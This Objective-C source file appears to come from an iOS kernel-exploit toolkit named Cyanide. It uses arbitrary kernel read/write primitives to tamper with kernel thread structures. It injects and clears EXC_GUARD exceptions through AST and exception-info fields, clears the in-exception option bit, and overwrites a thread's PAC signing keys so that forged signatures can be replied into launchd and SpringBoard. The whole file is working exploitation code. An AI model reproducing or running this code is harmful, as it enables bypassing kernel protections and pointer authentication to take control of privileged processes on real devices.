//
//  Thread.m
//  Cyanide
//
//  Created by seo on 4/4/26.
//

#import "Thread.h"

#import <Foundation/Foundation.h>
#import <unistd.h>
#import "../kexploit/kutils.h"
#import "../kexploit/krw.h"
#import "../kexploit/ksafe.h"
#import "../kexploit/offsets.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/terminus_bridge.h"
#import "../terminus/sources/krw/terminus_krw.h"

// xnu-10002.81.5/osfmk/kern/ast.h
#define AST_GUARD               0x1000

// xnu-10002.81.5/osfmk/kern/thread.h
#define TH_IN_MACH_EXCEPTION    0x8000          /* Thread is currently handling a mach exception */
#define TH_OPTIONS_OFF          0xc8ULL         /* thread->options (u16; bit15 = TH_IN_MACH_EXCEPTION) */

// xnu-11417.140.69/bsd/sys/reason.h
#define OS_REASON_GUARD         23
// xnu osfmk/mach/exception_types.h
#define RC_EXC_GUARD_TYPE       12

// iOS 27 24B5089g thread/CPU layout (lara-f2 docs/REMOTECALL.md §1):
//   thread+0x1b8 -> machine.cpu; cpu+0x30 = active_thread; cpu+0x4c = pending_ast.
#define RC_THREAD_CPU_OFF            0x1b8ULL
#define RC_CPU_ACTIVE_THREAD_OFF     0x30ULL
#define RC_CPU_PENDING_AST_OFF       0x4cULL

// ---- iOS 27 checked primitives, local to TaskRop ----------------------------
// A read is adopted only when two consecutive reads agree (up to 8 tries); a
// write is read back and retried (up to 6 tries). Read-modify-write of a u32
// always operates on the 8-byte aligned qword containing it (ast-4, task+off-4)
// so the adjacent 4 bytes are preserved — the 32-byte block write was what
// killed the Terminus read path on 27.2 (live 11:36:15).
bool thread_read64_checked(uint64_t addr, uint64_t *out)
{
    if (!out) return false;
    uint64_t prev = 0;
    bool have = false;
    for (int i = 0; i < 8; i++) {
        uint64_t v = 0;
        if (!early_kread_checked(addr, &v, sizeof(v))) return false;
        if (have && v == prev) { *out = v; return true; }
        prev = v; have = true;
        usleep(2000);
    }
    if (have) *out = prev;
    return false;
}

bool thread_write64_checked(uint64_t addr, uint64_t value)
{
    for (int i = 0; i < 6; i++) {
        if (terminus_backend_active()) {
            // Terminus H12 carrier rules (Revealer-team/Terminus demo):
            //  - the unsigned-max store needs a NONZERO high 32-bit lane;
            //  - it is monotonic, so it can only ADD bits (use it when the new
            //    qword is a superset of the current one — no transient zero);
            //  - anything else (bit clear, zero lane, kmax unavailable on the
            //    socket carrier) goes through the exact store, the only
            //    reliable route for zeros.
            uint64_t cur = 0;
            bool curOk = thread_read64_checked(addr, &cur);
            if (curOk && cur == value) return true;
            bool monotonic = curOk && ((value | cur) == value);
            if (monotonic && (value >> 32) != 0) {
                int r = krw_kmax64(addr, value);
                uint64_t maxBack = 0;
                if (r == 0 && thread_read64_checked(addr, &maxBack) && maxBack == value)
                    return true;
                // kmax refused (socket carrier has no kmax) or non-monotonic —
                // fall through to the exact store.
            }
            (void)krw_kwrite64_exact(addr, value);
        } else {
            kwrite64(addr, value);
        }
        uint64_t back = 0;
        if (thread_read64_checked(addr, &back) && back == value) return true;
        usleep(2000);
    }
    return false;
}

bool thread_read_u32_checked(uint64_t addr, uint32_t *out)
{
    if (!out) return false;
    uint64_t base = addr & ~7ULL;
    uint64_t q = 0;
    if (!thread_read64_checked(base, &q)) return false;
    *out = (uint32_t)(q >> ((addr & 7ULL) * 8));
    return true;
}

bool thread_write_u32_checked(uint64_t addr, uint32_t value)
{
    uint64_t base = addr & ~7ULL;
    unsigned shift = (unsigned)((addr & 7ULL) * 8);
    uint64_t mask = 0xffffffffULL << shift;
    for (int i = 0; i < 6; i++) {
        uint64_t q = 0;
        if (thread_read64_checked(base, &q)) {
            uint64_t nq = (q & ~mask) | ((uint64_t)value << shift);
            if (nq == q) return true;
            if (thread_write64_checked(base, nq)) return true;
        }
        usleep(2000);
    }
    return false;
}

// Clear TH_IN_MACH_EXCEPTION (thread+0xc8 bit15) before replying a state: the
// exception-reply conversion takes the in-exception path when it is set.
bool thread_clear_in_mach_exception(uint64_t thread)
{
    if (!is_kaddr_valid(thread)) return false;
    uint64_t q = 0, q2 = 0;
    if (!thread_read64_checked(thread + TH_OPTIONS_OFF, &q)) return false;
    if (!(q & TH_IN_MACH_EXCEPTION)) return true;

    if (terminus_backend_active()) {
        // Terminus demo rc_target_clear_in_mach_exception: the native zero
        // graph can republish parser residue instead of zero, so a plain zero
        // is not an exact clear, and the max carrier cannot clear the bit.
        // Step 1: exact store of zero, verify the bit is gone.
        // Step 2: max store of [padding=1][options] to restore the non-
        //         exception option bits (the other fields in this qword are
        //         transient scheduling state of the parked thread).
        uint64_t desiredOptions = q & 0xffffULL & ~(uint64_t)TH_IN_MACH_EXCEPTION;
        int r0 = 0;
        uint64_t q1 = 0;
        bool read1 = false;
        for (int attempt = 0; attempt < 3; attempt++) {
            r0 = krw_kwrite64_exact(thread + TH_OPTIONS_OFF, 0);
            read1 = thread_read64_checked(thread + TH_OPTIONS_OFF, &q1);
            if (r0 == 0 && read1 && !(q1 & TH_IN_MACH_EXCEPTION)) break;
            printf("[RC] tss: exact zero failed thread=%#llx q=%#llx r=%d now=%#llx "
                   "(attempt %d/3)\n", thread, q, r0, q1, attempt + 1);
            usleep(20000);
        }
        if (r0 != 0 || !read1 || (q1 & TH_IN_MACH_EXCEPTION))
            return false;
        int r1 = krw_kmax64(thread + TH_OPTIONS_OFF, (1ULL << 32) | desiredOptions);
        bool read2 = thread_read64_checked(thread + TH_OPTIONS_OFF, &q2);
        if (r1 != 0) {
            // kmax unavailable (socket carrier active) — exact store the
            // original qword with only the exception bit cleared.
            r1 = krw_kwrite64_exact(thread + TH_OPTIONS_OFF,
                                    q & ~(uint64_t)TH_IN_MACH_EXCEPTION);
            read2 = thread_read64_checked(thread + TH_OPTIONS_OFF, &q2);
        }
        bool ok = read2 && !(q2 & TH_IN_MACH_EXCEPTION);
        printf("[RemoteCall] [RC] tss: options thread=%#llx q=%#llx zero r=%d -> %#llx max r=%d -> %#llx ok=%d\n",
               thread, q, r0, q1, r1, q2, ok ? 1 : 0);
        if (ok) {
            // Fluidity RCPrepareCrossProcessExceptionReply: drain the carrier
            // AFTER the option-bit clear and immediately before the reply, so
            // no pending ANE model/store is still in flight when the kernel
            // applies the state.
            int qs = krw_transport_quiesce(4000);
            printf("[RemoteCall] [RC] tss: transport quiesce r=%d\n", qs);
        }
        return ok;
    }

    // Legacy / non-Terminus backend: 8B aligned RMW keeps the neighbor lane.
    if (!thread_write64_checked(thread + TH_OPTIONS_OFF, q & ~(uint64_t)TH_IN_MACH_EXCEPTION))
        return false;
    if (!thread_read64_checked(thread + TH_OPTIONS_OFF, &q2)) return false;
    return !(q2 & TH_IN_MACH_EXCEPTION);
}

bool inject_guard_exception(uint64_t thread, uint64_t code)
{
    if (!is_kaddr_valid(thread) || !is_kaddr_valid(thread_get_t_tro(thread))) {
        printf("[%s:%d] got invalid tro of thread, not injecting exception since thread is dead\n", __FUNCTION__, __LINE__);
        return false;
    }
    bool ios184 = SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"18.4");
    if (!off_thread_ast ||
        (ios184 ? (!off_thread_mach_exc_info_os_reason || !off_thread_mach_exc_info_code)
                : !off_thread_guard_exc_info_code)) {
        printf("[%s:%d] guard offsets missing (ast=%#x os_reason=%#x code=%#x "
               "guard_code=%#x) — refusing to write\n", __FUNCTION__, __LINE__,
               off_thread_ast, off_thread_mach_exc_info_os_reason,
               off_thread_mach_exc_info_code, off_thread_guard_exc_info_code);
        return false;
    }

    // Snapshot the guard record first so a partial write can be rolled back
    // (thread freed mid-arm, KRW dropped mid-write, ...).
    uint64_t oldInfo = 0, oldCode = 0, oldSub = 0;
    uint32_t oldAst = 0;
    if (ios184) {
        if (!thread_read64_checked(thread + off_thread_mach_exc_info_os_reason, &oldInfo) ||
            !thread_read64_checked(thread + off_thread_mach_exc_info_code, &oldCode) ||
            !thread_read64_checked(thread + off_thread_mach_exc_info_code + 8, &oldSub) ||
            !thread_read_u32_checked(thread + off_thread_ast, &oldAst)) {
            printf("[%s:%d] guard snapshot read failed on thread %#llx — NOT writing\n",
                   __FUNCTION__, __LINE__, thread);
            return false;
        }
    } else {
        if (!thread_read64_checked(thread + off_thread_guard_exc_info_code, &oldCode) ||
            !thread_read_u32_checked(thread + off_thread_ast, &oldAst)) {
            printf("[%s:%d] legacy guard snapshot read failed on thread %#llx — "
                   "NOT writing\n", __FUNCTION__, __LINE__, thread);
            return false;
        }
    }

    // 18.4+: os_reason = OS_REASON_GUARD (low 32), exception_type = EXC_GUARD
    // (high 32) — one 8-byte aligned write, value (12<<32)|23; code+8 = 0.
    // < 18.4: the old single guard_exc_info_code word.
    uint64_t osType = ((uint64_t)RC_EXC_GUARD_TYPE << 32) | (uint64_t)OS_REASON_GUARD;
    uint32_t newAst = oldAst | AST_GUARD;

    bool ok;
    if (ios184) {
        // Each write helper read-back-verifies its own field, so "all true"
        // is the full readback proof (no extra re-read pass — saves ANE budget).
        ok = thread_write64_checked(thread + off_thread_mach_exc_info_os_reason, osType)
          && thread_write64_checked(thread + off_thread_mach_exc_info_code, code)
          && thread_write64_checked(thread + off_thread_mach_exc_info_code + 8, 0)
          && thread_write_u32_checked(thread + off_thread_ast, newAst);
    } else {
        ok = thread_write64_checked(thread + off_thread_guard_exc_info_code, code)
          && thread_write_u32_checked(thread + off_thread_ast, newAst);
    }

    // If this thread is the CPU's current thread, raise its pending AST too so
    // the exception is taken on return to user mode immediately instead of
    // waiting for the thread's next natural AST point.
    uint64_t cpu = 0, active = 0;
    bool cpuTouched = false;
    uint32_t oldCpuAst = 0;
    if (ios184 && ok && thread_read64_checked(thread + RC_THREAD_CPU_OFF, &cpu) &&
        is_kaddr_valid(cpu) &&
        thread_read64_checked(cpu + RC_CPU_ACTIVE_THREAD_OFF, &active) &&
        active == thread) {
        if (thread_read_u32_checked(cpu + RC_CPU_PENDING_AST_OFF, &oldCpuAst)) {
            uint32_t newCpuAst = oldCpuAst | AST_GUARD;
            if (newCpuAst != oldCpuAst) {
                if (thread_write_u32_checked(cpu + RC_CPU_PENDING_AST_OFF, newCpuAst))
                    cpuTouched = true;
                else
                    ok = false;
            }
        }
    }

    if (!ok) {
        printf("[%s:%d] PARTIAL-WRITE ROLLBACK on thread %#llx — guard verify "
               "failed (thread freed mid-arm / KRW lost?); pre-write state restored\n",
               __FUNCTION__, __LINE__, thread);
        (void)thread_write_u32_checked(thread + off_thread_ast, oldAst);
        if (ios184) {
            (void)thread_write64_checked(thread + off_thread_mach_exc_info_os_reason, oldInfo);
            (void)thread_write64_checked(thread + off_thread_mach_exc_info_code, oldCode);
            (void)thread_write64_checked(thread + off_thread_mach_exc_info_code + 8, oldSub);
        } else {
            (void)thread_write64_checked(thread + off_thread_guard_exc_info_code, oldCode);
        }
        if (cpuTouched)
            (void)thread_write_u32_checked(cpu + RC_CPU_PENDING_AST_OFF, oldCpuAst);
        return false;
    }

    printf("[RemoteCall] [RC] guard inject OK thread=%#llx ast=%#x cpu_ast=%d code=%#llx\n",
           thread, newAst, cpuTouched ? 1 : 0, code);
    return true;
}

bool clear_guard_exception(uint64_t thread)
{
    // Round 16: validity + ownership gates. The un-arm runs on timeout/
    // abandon/stop — possibly seconds after arming — and launchd threads die
    // in between. The slot may be FREED (a kread on a trimmed zone page
    // faults the kernel synchronously — the copy_validate class) or REUSED by
    // another live thread (a kwrite then corrupts an object we do not own).
    // So: gate the reads, then gate the WRITE on the read-back proving this
    // slot still carries OUR arm.
    if (!is_kaddr_valid(thread)) {
        printf("[%s:%d] un-arm skipped: thread %#llx not a kernel pointer\n",
               __FUNCTION__, __LINE__, thread);
        return false;
    }
    uint32_t span = MAX(off_thread_ast + 4,
                    MAX(off_thread_mach_exc_info_code + 8,
                        off_thread_guard_exc_info_code + 8));
    // The ksafe map is a snapshot taken when it was brought up. A thread
    // created after that reads as "not mapped" although it is live and armed;
    // skipping its un-arm left the guard pending and SpringBoard died of that
    // EXC_GUARD. Refresh the snapshot and re-check before skipping.
    if (ksafe_available() && !kaddr_is_mapped(thread, span)) {
        (void)ksafe_refresh();
        if (!kaddr_is_mapped(thread, span)) {
            printf("[%s:%d] un-arm skipped: thread %#llx outside the ksafe map "
                   "even after a refresh — no deref\n",
                   __FUNCTION__, __LINE__, thread);
            ksafe_describe(thread, span);
            return false;
        }
        printf("[%s:%d] thread %#llx mapped after a ksafe refresh — un-arming\n",
               __FUNCTION__, __LINE__, thread);
    }
    krw_op_error_clear();   // sticky/process-wide — reflect only THIS read
    uint32_t ast = 0;
    bool astRead = thread_read_u32_checked(thread + off_thread_ast, &ast);
    if (!astRead || krw_op_error()) {
        printf("[%s:%d] UN-ARM UNVERIFIABLE on thread %#llx — ast read "
               "zero-filled/failed (KRW op-error); NOT writing. If the thread is "
               "live and armed, its guard may orphan at teardown\n",
               __FUNCTION__, __LINE__, thread);
        return false;
    }
    if (!(ast & AST_GUARD)) {
        // Not armed: already cleared, the trap was already consumed, or the
        // slot was freed/reused — nothing of ours is there.
        return true;
    }

    if (!thread_write_u32_checked(thread + off_thread_ast, ast & ~AST_GUARD)) {
        printf("[%s:%d] UN-ARM WRITE FAILED on thread %#llx (ast=%#x)\n",
               __FUNCTION__, __LINE__, thread, ast);
        return false;
    }

    uint32_t astAfter = 0;
    if (!thread_read_u32_checked(thread + off_thread_ast, &astAfter))
        astAfter = ast;
    bool cleared = !(astAfter & AST_GUARD);
    if (!cleared) {
        printf("[%s:%d] UN-ARM VERIFY FAILED on thread %#llx (ast=%#x still has "
               "AST_GUARD) — orphaned-guard risk if this session tears down\n",
               __FUNCTION__, __LINE__, thread, astAfter);
    }

    // Symmetric CPU pending AST: only if this thread is the CPU's active one.
    {
        uint64_t cpu = 0, active = 0;
        uint32_t cpuAst = 0;
        if (thread_read64_checked(thread + RC_THREAD_CPU_OFF, &cpu) &&
            is_kaddr_valid(cpu) &&
            thread_read64_checked(cpu + RC_CPU_ACTIVE_THREAD_OFF, &active) &&
            active == thread &&
            thread_read_u32_checked(cpu + RC_CPU_PENDING_AST_OFF, &cpuAst) &&
            (cpuAst & AST_GUARD)) {
            (void)thread_write_u32_checked(cpu + RC_CPU_PENDING_AST_OFF,
                                           cpuAst & ~AST_GUARD);
        }
    }

    if (SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"18.4")) {
        uint64_t info = 0;
        if (thread_read64_checked(thread + off_thread_mach_exc_info_os_reason, &info) &&
            (uint32_t)info == OS_REASON_GUARD) {
            (void)thread_write64_checked(thread + off_thread_mach_exc_info_os_reason, 0);
            (void)thread_write64_checked(thread + off_thread_mach_exc_info_code, 0);
            (void)thread_write64_checked(thread + off_thread_mach_exc_info_code + 8, 0);
        }
    } else {
        (void)thread_write64_checked(thread + off_thread_guard_exc_info_code, 0);
    }
    return cleared;
}

bool thread_get_state_wrapper(mach_port_t machThread, arm_thread_state64_internal *outState)
{
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(machThread, ARM_THREAD_STATE64, (thread_state_t)outState, &count);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Unable to read thread state: 0x%x (%s)", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }
    return true;
}

bool thread_set_state_wrapper(mach_port_t machThread, uint64_t threadAddr, arm_thread_state64_internal *state)
{
    uint16_t options = 0;
    if (threadAddr) {
        options = thread_get_options(threadAddr);
        options |= TH_IN_MACH_EXCEPTION;
        thread_set_options(threadAddr, options);
    }

    kern_return_t kr = thread_set_state(machThread, ARM_THREAD_STATE64, (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Failed thread_set_state: 0x%x (%s)", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }

    if (threadAddr) {
        options &= ~TH_IN_MACH_EXCEPTION;
        thread_set_options(threadAddr, options);
    }
    return true;
}

bool thread_resume_wrapper(mach_port_t machThread)
{
    kern_return_t kr = thread_resume(machThread);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Unable to resume thread: 0x%x (%s)\n", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }
    return true;
}

// F-10: kwrite64 is fail-safe (a skipped write is silent), and a skipped key
// write means the gadget signs with the thread's PREVIOUS keys — a bad
// signature that would be replied into launchd/SpringBoard. Read both words
// back with the per-call checked read and require an exact match; false =
// do not use this thread to sign.
bool thread_set_pac_keys(uint64_t threadAddr, uint64_t keyA, uint64_t keyB)
{
    kwrite64(threadAddr + off_thread_machine_rop_pid, keyA);
    kwrite64(threadAddr + off_thread_machine_jop_pid, keyB);
    uint64_t gotA = 0, gotB = 0;
    if (!early_kread_checked(threadAddr + off_thread_machine_rop_pid, &gotA, sizeof(gotA)) ||
        !early_kread_checked(threadAddr + off_thread_machine_jop_pid, &gotB, sizeof(gotB))) {
        printf("[%s:%d] key read-back failed (thread 0x%llx)\n",
               __FUNCTION__, __LINE__, threadAddr);
        return false;
    }
    if (gotA != keyA || gotB != keyB) {
        printf("[%s:%d] key read-back mismatch (thread 0x%llx): A %s, B %s\n",
               __FUNCTION__, __LINE__, threadAddr,
               gotA == keyA ? "ok" : "MISMATCH", gotB == keyB ? "ok" : "MISMATCH");
        return false;
    }
    return true;
}
